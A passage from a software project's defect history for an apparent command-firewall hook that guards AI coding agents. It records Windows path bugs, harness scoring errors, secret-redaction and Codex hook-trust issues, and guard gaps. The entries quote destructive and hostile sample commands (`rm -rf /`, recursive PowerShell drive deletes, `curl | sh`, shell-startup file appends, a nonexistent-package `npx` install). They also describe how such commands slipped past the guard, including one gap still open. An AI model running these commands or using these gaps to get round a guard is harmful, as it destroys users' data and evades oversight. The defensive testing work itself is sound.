A lossy shape candidate now competes with the log path and the shorter wins; a fact-preserving shape
keeps its precedence. The other six: a state store whose tables vanished raised
`sqlite3.OperationalError` instead of rebuilding; artifacts were indexed with an empty session column,
which made the cross-session refusal vacuous; two features were both named `style`, so one was
unreachable by name; the style note was delivered twice because its two paths keyed the marker
differently; and the redaction count was recorded on two rows per call, so every total doubled.

### The harness bug that mislabelled a case

The attack-corpus runner scored a multi-step sequence by its LAST step only. A sequence that blocks
at step one and continues quietly therefore read as an allow, which is why `export BASH_ENV=/tmp/e >>
~/.bashrc` looked like a regression (the append blocks; the second step does not) and why the
hooksPath and pager sequences read as allows. A sequence is now scored on every step and reports the
step that fired. Nine cases moved from xfail to pass on that fix alone.

## A class: the resolver returns nothing, and the caller reads nothing as nothing to judge

Three instances in one night, which makes it a pattern rather than bad luck. The shape is always the same: a
resolver is handed an input it does not recognise, returns an empty result instead of saying so, and the rule above
it treats the empty result as "this command does nothing of the kind" rather than "I did not understand this input".

1. The `rm` terminator. `rm -rf .` under a `cd` earlier in the pipeline resolved to nothing and allowed.
2. A bare relative name. `_write_targets` drops `CLAUDE.md` because path resolution decides a bare name is not a
   path, so `echo rule | tee -a CLAUDE.md` and `sed -i s/x/y/ package.json` produced an empty list and no rule ran.
   Found by row 70; fixed with `_written_names`, which returns resolved paths and as-written names together.
3. The heredoc body. `python - <<'PY'` handed the interpreter its script on stdin, which is not an operand, so the
   whole interpreter family judged an empty script.

The fix in each case was to make the resolver return the thing it could see. The sweep that survives past tonight:
every call site that reads an empty list, an empty string or a `None` from a resolver as a negative finding, and
asks whether an unparsed input could also have produced it. The corpus catches these when a case happens to use the
unrecognised spelling; code review does not, because the empty result looks exactly like a clean answer.

## A second class: a harness that reports success while the thing it wrapped failed

Two instances tonight, both of them a check whose exit status was never read.

1. The corpus runner stripped `PYTHONPATH`, the hook could not import, every call failed, and the failed calls were
   scored as warns - a page of reassuring output from a completely broken run.
2. `pytest ... | tail -3` reported success because a pipeline's exit status is the last command's. A suite piped
   anywhere hides its own failure, and the commit that followed carried a red suite.

The rule that follows: a check is only a check if its exit code is read. Score a harness by the exit status of the
thing under test, not by whether its output looks plausible, and never put a gate behind a pipe without `pipefail` or
an explicit status check.

## A third class, the sibling of the silent no-op: an exception read as a clean verdict

The staged-chain guard wraps rule evaluation in `except Exception` so a broken rule can never block a command. The
cost is the worst failure mode in the codebase: a rule that raises on every call is present, tested for existence, and
dead. Tonight one did exactly that - a new warn path referenced `staged_warn` before it was ever assigned, every call
raised UnboundLocalError, the except swallowed it, and the rule looked wired while doing nothing. It was found only
because the rule was added and watched not firing.

Two changes, both of which matter beyond this one rule:

1. The except now writes the exception type and message to stderr and records a `rule_error` metric, so a dead rule
   shows up in the action log instead of vanishing.
2. `HOOKBRAKE_DEBUG_RAISE=1` makes it re-raise, and `tests/test_properties.py` runs twenty representative commands
   through the hook with that set, failing if the guard raises on any of them. A smoke test across the command shapes
   the corpus uses would have caught this in a second.

The class is the sibling of the silent no-op: one reads an empty result as "nothing to judge", the other turns an
exception into a clean verdict. Both make a missing check indistinguishable from a passing one.

## 17. The Windows leg, 2026-12-21

The last Windows run that completed (windows-latest, 6f25e1f, 12:45Z) failed 19 tests. They split two ways, and the
split matters: a product gap needs a fix, a runner-speed bound needs a different number.

### Product, and fixed at bffd323

One cause sat behind most of them. `canonical()` resolved a POSIX-style absolute path with `os.path`, which on Windows
turns `/etc/passwd` into `D:\etc\passwd`. Every system-root and protected-path comparison then missed, so on Windows
`rm -rf /usr/*` was allowed, a delete through a symlink to a protected path was allowed, and rows 61 and 63 missed.

- POSIX-style absolute paths keep their POSIX shape on Windows; the working directory's separators are normalised so a
  relative word still joins.
- `rm -fr *` in the working directory missed because the glob base and the event's cwd arrive as `C:/proj` and
  `c:\proj`. `_same_path` folds separators and case for Windows paths only.
- `state.db` under contention raised `PermissionError: [WinError 32]` because the retry only caught
  `sqlite3.OperationalError`. Both are the same contention now, a failed close is not a failed command, and the attempt
  count stays at three: five attempts stalled the hook for 5.6s in the test that holds the database open on purpose.

`tests/test_windows_semantics.py` exercises all of this on any platform by giving the resolver a Windows view with
`ntpath`, the same technique the macOS cases use with a patched `realpath`. It covers the POSIX path shape, the
drive-path normalisation, the relative join, `/usr/*` denying, `rm -fr *` denying, an ordinary `rm -rf build` allowing,
the WinError 32 retry, and that a real error is not retried.

### Runner speed, scaled rather than loosened

- The firewall performance bound (0.66s against a 0.5s limit) is a shared-runner measurement. The budget now scales to
  1.5s on Windows and doubles under CI, and the test says why.
- The codex shim rewrite bound (32 against 12) is Windows' own `& "hbw" token` quoting, about twenty characters of
  platform syntax. The bound is per platform now.

### The whole-hook Windows leg

The whole-hook Windows leg has run. `tests/test_windows_leg.py` carries the four named steps - the state database
exists after the hook fires, `rm -rf /` decides deny, the exit code is 2, and `echo hi` decides not-deny and exits 0 -
and it passed on windows-latest on Python 3.10, 3.12 and 3.14 in run 51034834323 on head 1f84a41. The Windows claim is
"tested on Windows".

## 18. Windows performance: the import machinery ran once per delete operand (fixed)

| ID | What | Trigger | Module | Severity | Status |
| --- | --- | --- | --- | --- | --- |
| PERF-1 | A recursive delete naming thousands of operands spent about 1.5ms of CPU per operand on Windows: `expand_tilde` imported `pwd` for every path any rule judged, and on Windows that import fails every time and Python does not cache a failed import | `rm ` repeated 6666 times (a 20000-character command), strict or not | `syntax/resolve.py` `expand_tilde` -> `canonical("~", ...)` | high | closed |

**Measured before, on a hosted `windows-latest` runner, Python 3.12.** The 6666-operand `rm` cost **10.031s of CPU,
1.505ms an operand**. The profile named the cause outright: **482,174 `find_spec` calls, 2,410,870
`importlib._bootstrap_external._path_join` calls, and 3.4s of `nt.stat`**. `os.path.realpath` - the cost this entry
originally blamed - was 0.120ms a call and 0.797s in total, about 8% of the check, and `os.path.islink` was 0.031s.

**Why Windows and not Linux.** `expand_tilde` needs the passwd database to expand `~`, and it imported `pwd` inside the
function. On Linux that import succeeds and every later one is a `sys.modules` lookup, so the same shape cost about a
second. On Windows the import fails every time, and Python does not cache a failed import, so the whole finder
machinery ran again for each of the two `canonical("~", ...)` calls an operand makes - about 36 `find_spec` calls each.
The guard was doing per-operand work that the platform made twenty times more expensive.

**Measured after the fix, same harness, same runner.** **0.109s of CPU, 0.016ms an operand**, 92 times less, and the
profile contains no import machinery at all: the slowest work left is ordinary lexer and parser time.

**The fix.** `_pwd()` imports once and remembers the module, still lazily so the package still imports on a platform
without `pwd` (`tests/test_no_posix_only_attributes.py` pins that a module-scope import is not allowed). `_passwd_home()`
wraps the lookup, and `getuid` is read with `getattr`, because a Windows payload has no `os.getuid` - three existing
Windows-semantics tests caught that when the first version of this fix raised instead of falling back.

**The test.** `tests/test_tilde_import_cost.py` counts imports of `pwd` while a 6666-operand delete is judged: 6666
before the fix, at most 1 after. The count is the property the cost followed.

**The ceiling.** The Windows timing bound was raised to 60s while this defect was open. With the cost gone, both
platforms carry one bound of 15s, set from the slowest of the 72 shape runs measured on the fixed build: 1.172s
(`newlines`, n=20000) on `windows-latest`, 0.795s on Linux.

**Closed.** Filed as issue #38, fixed in 3925c97, merged to main in f945399, and the issue is closed with
the numbers above.

## 19. Introduced and fixed inside the unreleased 0.7.0 cycle

Three defects were introduced by the 0.7.0 work itself and fixed before any release was cut. They are here rather
than only in the finding registers because a reader looking for "what went wrong in this project" looks in this
file, and a defect that never reached a user is still a defect worth finding in the history.

The window, stated so it can be checked: the last release is **0.6.0** (`v0.6.0`, `c6f8e27`, 25 December 2026) and
`pyproject.toml` still says 0.6.0 at the head this was written against. Everything below was introduced after
`v0.6.0` and fixed before the next tag, **except the second one, which shipped in 0.6.0** - see its entry.

| ID | What | Where | Found by | Fixed in | Ever in a release? |
| --- | --- | --- | --- | --- | --- |
| PG-02 | The provenance store wrote tool inputs and file-write values verbatim, so a secret typed on a command line landed in `provenance.db` in the clear | `src/hookbrake/provenance_store.py` | the HB-04 canary test, on the first rebase after the gate merged | #46 (`f59d231`, `d7e45cb`) | **No.** Introduced with the gate (`e5f2ad2`, 23 Dec), which is not in `v0.6.0` |
| WR-01 | The wrapper emitted the payload through a text stream - the buffered path on both streams, the opt-in stream mode on stderr - so on Windows every LF became CRLF and a wrapped command's output was not byte-exact | `src/hookbrake/wrapper.py`, `_process_stream` in `run_wrapped_command` | the Windows cells of `test_stdin_is_passed_through_byte_for_byte` | #50 (`1482327`) and #57 (`6954d5f`) | **Yes - 0.6.0.** Introduced `74e677f` (13 Dec), which *is* in `v0.6.0`; the fix is not |
| CFG-05 | `provenance_gate` was a config field the loader did not know, so a default-on gate that can deny a command could not be set to `warn` or `off` by any supported route | `src/hookbrake/config.py`, `src/hookbrake/configui.py` | the #55 review of the release notes against the code | #55 (`9cda4bd`), release note corrected in #56 (`2cc2928`) | **No.** The field arrived with the gate (`e5f2ad2`), not in `v0.6.0` |

### PG-02 - a secret typed on a command line reached `provenance.db`

The provenance gate records what a session read and touched, so that a later write can be judged against where its
content came from. It stored those values as they arrived: a `git clone https://ghp_...@github.com/org/repo`
produced a URL, a host and a package spec, and each carried the token into the database verbatim. The command line
itself went in the same way, which is where a secret most often is.

Found by the canary test this project already had for HB-04: the first rebase onto a main carrying the gate made
`test_no_file_hookbrake_writes_holds_the_canary` fail with `the token was written in plaintext to
['provenance.db']`. That is the point of a canary that looks in every file the tool writes - it did not need to
know the gate existed to catch it.

Fixed in #46: three value-bearing writes redact through `redact_value`/`redact_values` (strict), and the test suite
asserts there are exactly five INSERTs into that database and that the three value-bearing ones redact, so a fourth
value-bearing write added later fails the test rather than the canary. Full detail, including the exposure window
and the deny-message path, is in the trust-readiness register's PG-01 and PG-01a rows.

### WR-01 - the wrapper rewrote newlines on Windows (shipped in 0.6.0)

`_process_stream` emitted the child's payload with `execution.emit_text`, which writes to `sys.stdout`. On POSIX a
text stream is byte-exact; on Windows it turns every `"\n"` into `"\r\n"` on write. A wrapped command that emitted
LF came back through the wrapper as CRLF, so the output was not the command's output, and every character count
beside it described the platform's line endings rather than the payload.

**This one did reach users.** It was introduced on 13 December (`74e677f`, the execution-contract commit) and that
commit is an ancestor of `v0.6.0`, so a Windows user of 0.6.0 running `hookbrake wrap` had it. It is the only one of
the three that is not confined to the unreleased cycle, and the entry says so rather than borrowing the other two's
clean window. The streaming path had used `emit_exact` (bytes to the buffer) for stdout from the start; its stderr
drain and the whole of the buffered path had not.

Fixed in #50 (`1482327`) for the buffered path: both of its streams go through `emit_exact`, so a payload that was not
transformed leaves the process byte for byte. The test is unchanged - it was right and the wrapper was what differed.

#50 left two payload paths on a text stream, both found on 27 December while checking this entry against the code and
both fixed before the tag in #57 (`6954d5f`): the opt-in stream mode's stderr (`_run_stream`'s `_drain_stderr`, three
call sites, in `v0.6.0` since `8353357`) and the binary path's redacted lossy payload, which is what a stream that is
not valid UTF-8 is shown as when a secret is found in it. `tests/test_emission_windows_newlines.py` replaces the two
streams with ones that translate newlines on `write()` the way Windows does, so the defect is reproducible on a Linux
runner; two of its four tests fail without the fix.

What is still on a text stream is HookBrake's own messages - the agent-tools hint, the launch-failure line, the
"withheld" notice, the redaction notice - and nothing that carries the child's output. Those lines can have their
newlines rewritten on Windows; a command's output cannot.

### CFG-05 - the gate's mode could not be set

`provenance_gate` was a field on the config object and `provenance.gate_mode()` read it, but the loader builds its
known keys from the bool, int, list and enum field lists and the key was in none of them. A `config.toml` carrying
it loaded with "ignoring unknown key", and `hookbrake config set provenance_gate warn` refused it as an unknown
setting. So a gate that is on by default and can deny a command ran in `enforce` with no supported way to soften or
disable it.

Found by reading the 0.7.0 release notes against the code rather than trusting them - the notes said the mode was
configurable, and the loader disagreed.

Fixed in #55 (`9cda4bd`): `provenance_gate` is an enum field with values `off`, `warn`, `enforce`, with a
description in the config UI, and `tests/test_provenance_gate_setting.py` (nine tests, seven failing on the parent
commit) pins that the key loads without the unknown-key warning, that `gate_mode()` follows it, that an invalid
value is refused by both the CLI and the loader, and that every enum field has a description. The release note was
corrected in #56 (`2cc2928`) to say how the mode is set.

## 20. Found while measuring the Codex savings route

These three came out of one stopped batch: the measurement arm installed the Codex hook, the hook never ran, and two
of our own artifacts were read as evidence that it had. They are here together because each one is a way the product
said something about the guard that was not true, and the batch believed all three.

| ID | What | Where | Found by | Fixed in | Ever in a release? |
| --- | --- | --- | --- | --- | --- |
| CDX-01 | `hookbrake install --codex` printed "installed" and said nothing about whether Codex would load the file. Codex runs a project's hooks only when the project is trusted **and** the hook itself has been reviewed, and each missing half fails silently | `src/hookbrake/installer.py`, `src/hookbrake/cli.py` (`_handle_install`, `_report_codex_trust`) | the savings batch: a guarded Codex arm whose hook file was never loaded, because the project was untrusted and `--dangerously-bypass-hook-trust` does not change that | #58 (`da73920`) | No. The Codex adapter predates 0.6.0, so the silence did, but no released build was measured against it |
| CDX-02 | The install's own guard proof ran the hook and its deny was written into session accounting as a `firewall_blocked` event under a synthetic session, so `hookbrake stats` reported a blocked force-push on a project where nobody had run a command. The proof also wrote a `hook_seen` liveness record, which made the hook look loaded by a host | `src/hookbrake/hostcheck.py` (`run_hook`, `offline_check`), `src/hookbrake/cli.py` (deny metric), `src/hookbrake/state.py` (`stats` totals) | the same batch: its "the hook loads and runs" evidence was our own install probe | #58 (`da73920`) | No |
| CDX-03 | Run from a subdirectory of a repository, the install's proof read the hook command from the current directory while the install wrote the file at the repository root, so a correct install printed NOT GUARDING | `src/hookbrake/cli.py` (`_handle_install`) | writing the tests for CDX-01 | #58 (`da73920`) | No |

### CDX-01 - an install that could not tell the user the host would not load the hook

Codex loads `.codex/hooks.json` only from trusted project layers, and it runs a hook only after that hook's own
definition has been reviewed and trusted, recorded against the definition's hash. `--trust` records the project;
`--dangerously-bypass-hook-trust` skips the per-hook review for one invocation. Neither one alone makes a project hook
run, and both failures are silent: the hook file sits there, the host starts normally, and no tool call is checked.
Reproduced with the 0.180.0 binary: in an untrusted project, `codex exec` prints "Untrusted project-local
configuration is disabled" with and without `--dangerously-bypass-hook-trust`, and the warning disappears only with
`--trust`.

The install now reads `$CODEX_HOME/config.toml`, reports whether the project is recorded as trusted, and names both
requirements with the command for each, including that neither is sufficient alone. `docs/support-matrix.md` carries
the same two bullets.

### CDX-02 - the probe manufactured the evidence that misled the batch

`hookbrake install` proves the deny path by running the installed hook itself. That deny is real, and it took the
normal pre-tool path, so it wrote `firewall_blocked` with the rule id into `state.db` under `hb-s-` plus a digest of
`hookbrake-selfcheck`, and it wrote a `hook_seen` record. The batch then read both as proof that Codex had loaded the
hook and run it, which was the opposite of what had happened: nothing had run the hook, and no session had been
blocked. A probe deny is now recorded as `probe_blocked`, no liveness record is written, and `stats` excludes probe
rows from its totals. A real host deny still lands as `firewall_blocked` under the session that made it, and
`tests/test_codex_trust_and_probe_accounting.py` pins both directions.

### CDX-03 - the proof looked in the wrong directory

A project-scoped hook is written at the repository root, and the proof read the hook command from the current
directory. From any subdirectory of a repository, a correct install therefore printed NOT GUARDING, which is a false
alarm about our own file. The proof now runs against the file the install wrote, and the trust advice names the
repository root rather than the subdirectory the install was run from.

## 21. The guard refusing the model's own command, and the gap that hid behind it

Two rows from the F3 measurement run. The first is a defect that cost a measured family its result; the second is
what the first one had been hiding, and it is open.

| ID | What | Where | Found by | Fixed in | Ever in a release? |
| --- | --- | --- | --- | --- | --- |
| SYN-01 | A quoted program passed to `bash -c` was judged from a fragment: the switch's raw text is cut at the first inner quote, so a quoted heredoc write gave the parser `'cat`, which reads as nothing, and the guard denied an ordinary write as `unreadable-inline-code`, exit 2, nothing written | `src/hookbrake/syntax/rules.py` (`_check_inline_script`) | the F3 guarded runs: the model's own command refused in all four, and the retry was the extra turn that made the family lose | #59 (`1978e4c`) | No. The inline-code rule is older than 0.6.0, but no released build was measured through `wrap --cmd-file` this way |
| SYN-02 | **Open.** `cmd /c "powershell -c Remove-Item -Recurse -Force C:\\"` is refused only because its switch slice cannot be read. Read properly, the destructive rule does not catch it, so the block is accidental | `src/hookbrake/syntax/rules.py` (`_check_inline_script`, the `cmd`/`powershell` readings) | the SYN-01 fix: the attack corpus case `L3-shell-wrapper-197-d` went from block to allow as soon as the slice was read correctly | not fixed | No released build relies on it, but the corpus does, which is the problem |

### SYN-01 - the switch's slice is not the program

`hookbrake wrap --cmd-file` runs the command file as `bash -c <program>`, and the firewall judges that command line.
The value attached to `-c` is the raw text after the switch, so for a quoted program it is a slice cut at the first
inner quote. The captured command from F3 pair 1 - a heredoc write, two `sed -i` edits, a second heredoc append -
gave the switch the four-character fragment `'cat`, no dialect could read it, and the command was refused before it
ran. Nothing about heredocs or `sed` was required: any quoted program containing a quote can be cut the same way.

Fixed in #59: when no dialect can read the switch's slice, the guard tries the longest word that parses, since the
words carry the same text with the shell's quoting already resolved, and calls the command unreadable only when none
does. Inline programs are still parsed and judged on what they do; `cat | ` and `echo $((1+` still deny, `rm -rf /`
and `curl | sh` still deny on their own rules.

### SYN-02 - a block that happens for the wrong reason (open)

The first version of the SYN-01 fix preferred the resolved word unconditionally, and the attack corpus caught what
that did: `cmd /c "powershell -c Remove-Item -Recurse -Force C:\\"` (`L3-shell-wrapper-197-d`) went from
`block-or-warn` to `allow`. Its refusal had never come from the destructive rule. It came from the same unreadable
slice, which is to say from a parse failure, which is to say by accident.

The fix is therefore restricted to POSIX shell verbs and the Windows readings are unchanged. That keeps the corpus
green and leaves the gap exactly where it was, which is the point of recording it: **the refusal of that command must
not be counted as coverage.** Reading the Windows switch correctly and catching `Remove-Item -Recurse -Force` on a
drive root is its own change, with its own tests, and it should land before anyone cites that corpus case as proof
that Windows recursive deletes are covered.

## 22. The package check that allowed a command it could not check

| ID | What | Where | Found by | Fixed in | Ever in a release? |
| --- | --- | --- | --- | --- | --- |
| PKG-01 | A package lookup that missed the hook's budget was cached as unknown and treated as no opinion, so an install nobody could check was allowed with no word, and the attack corpus recorded it as a pass | `src/hookbrake/packagecheck.py` (`find_missing_packages`, `BUDGET_S`), `src/hookbrake/firewall.py` (`_package_result`) | a red `L2-supply-chain-i-09-d` on macos-latest 3.14 in #61's matrix, in a docs-only PR, while the same cell passed in the runs either side and on rerun | #63 (`unchecked` list plus the `package-unverified` warning) | Yes, for anyone who enabled `package_check`: the silent allow has been there since the check landed. Off by default |

### PKG-01 - an answer we did not get is not a pass

`npx --yes some-random-cli` is expected to block or warn: the package does not exist on npm, which is the slopsquatting
shape. On one macos-latest 3.14 cell it came out `allow`, and the corpus recorded that as a pass. Nothing in the diff
could cause it: the same cell passed in the two runs either side of it, and on rerun.

The cause is the check's own latency budget. Every lookup for one command shares `BUDGET_S` (0.5 s), because a hook
that stalls on every install is a hook people uninstall. A cold DNS and TLS handshake on a fresh macOS runner can miss
half a second, and a miss was cached as `unknown` (state 2) and returned as "no opinion", so the command went ahead and
said nothing. On a warm network the same command 404s and is denied.

`check_packages` now returns the unchecked names alongside the missing ones, and `_package_result` warns on them with
its own rule id (`package-unverified`), including on the cached non-answer. A definite 404 still reports
`package-not-found` and still denies when `package_check_block` is on. `tests/test_package_check_unverified.py` pins
both directions, and its firewall test fails deterministically against the old behaviour because it makes the lookup
hang rather than relying on a real network being slow.

What this does not fix: the check still cannot answer while the registry is unreachable, and it now says so on every
install in that window (the unknown cache keeps that to one warning per five minutes per name).
